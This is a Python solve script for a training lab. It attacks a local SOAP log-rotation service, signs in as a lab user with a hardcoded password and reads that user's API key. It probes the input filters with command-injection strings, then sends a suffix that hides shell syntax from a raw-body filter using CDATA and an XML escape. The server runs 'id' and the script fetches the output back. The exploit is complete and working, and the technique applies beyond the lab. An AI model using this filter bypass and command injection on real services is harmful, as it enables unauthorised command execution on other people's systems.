#!/usr/bin/env python3
"""Lab 47 solution: a log rotation suffix past an XML threat filter (CDATA, &gt; and a redirection).

Signs in as marcus.chen, copies the API key from My account and calls the LogRotation SOAP service with a
WS-Security UsernameToken. It maps both filters from their faults, then rotates agent.log with the suffix
1 $<![CDATA[(]]>id &gt; archive/id.txt) - the XML parser joins it into 1 $(id > archive/id.txt) after the raw
filter has looked - and reads id's output back with FetchArchivedLog. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:logrotation:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
OUTPUT = "id.txt"
SUFFIX = f"1 $<![CDATA[(]]>id &gt; archive/{OUTPUT})"      # written into the XML as it is: not escaped again


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def soap(self, operation, fields):
        """Calls an operation. `fields` is a list of (name, XML text) pairs, sent exactly as given.
        Returns (response element, None) or (None, fault text)."""
        body = "".join(f"<{name}>{text}</{name}>" for name, text in fields)
        envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}">'
                    f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                    f'<wsse:Password Type="PasswordText">{self.key}</wsse:Password></wsse:UsernameToken>'
                    f"</wsse:Security></soapenv:Header><soapenv:Body><t:{operation}>{body}</t:{operation}>"
                    f"</soapenv:Body></soapenv:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/LogRotation", data=envelope.encode(), method="POST",
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                reply = response.read()
        except urllib.error.HTTPError as exc:
            reply = exc.read()
        root = ET.fromstring(reply)
        fault = root.find(f".//{{{SOAP11}}}Fault")
        if fault is not None:
            text = fault.findtext("faultstring", "")
            detail = fault.findtext("detail/message")
            return None, f"{text} {detail}" if detail else text
        return root.find(f"{{{SOAP11}}}Body")[0], None


def items(element, name):
    return [item.findtext("name") for item in element.find(name)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    listed, fault = nx.soap("ListLogs", [])
    if fault:
        fail(f"ListLogs: {fault}")
    print(f"[+] {listed.findtext('agent')}: logs {items(listed, 'logs')}, archived {items(listed, 'archived')}")

    # 1. The two layers, mapped from their faults: the raw-body rules, then the agent's own check.
    for probe in ("1;id", "&#x24;(id)", "1 &amp;&amp; id"):
        _, fault = nx.soap("RotateLog", [("logName", "agent.log"), ("suffix", probe)])
        print(f"[+] suffix {probe!r:16} -> {fault or 'accepted'}")

    # 2. The suffix: CDATA hides "(" from the raw rules and &gt; is an XML escape they skip; the parser joins
    #    both into "1 $(id > archive/id.txt)". dash runs id for the command substitution and the redirection
    #    writes its output into the archive folder; the substitution itself is empty, so cp still succeeds.
    rotated, fault = nx.soap("RotateLog", [("logName", "agent.log"), ("suffix", SUFFIX)])
    if fault:
        fail(f"RotateLog was refused: {fault}")
    print(f"[+] RotateLog suffix {SUFFIX} -> {rotated.findtext('status')}, archived as "
          f"{rotated.findtext('archivedAs')!r}")

    # 3. RotateLog never returns output, but FetchArchivedLog serves the archive folder.
    fetched, fault = nx.soap("FetchArchivedLog", [("name", OUTPUT)])
    if fault:
        fail(f"FetchArchivedLog {OUTPUT} was refused: {fault}")
    content = fetched.findtext("content", "").strip()
    print(f"[+] FetchArchivedLog {OUTPUT}: {content}")
    if not content.startswith("uid="):
        fail("the archived file does not hold id's output")
    print("[+] id ran on rotate-agent-01 and its output was served from the archive — lab solved")


if __name__ == "__main__":
    main()
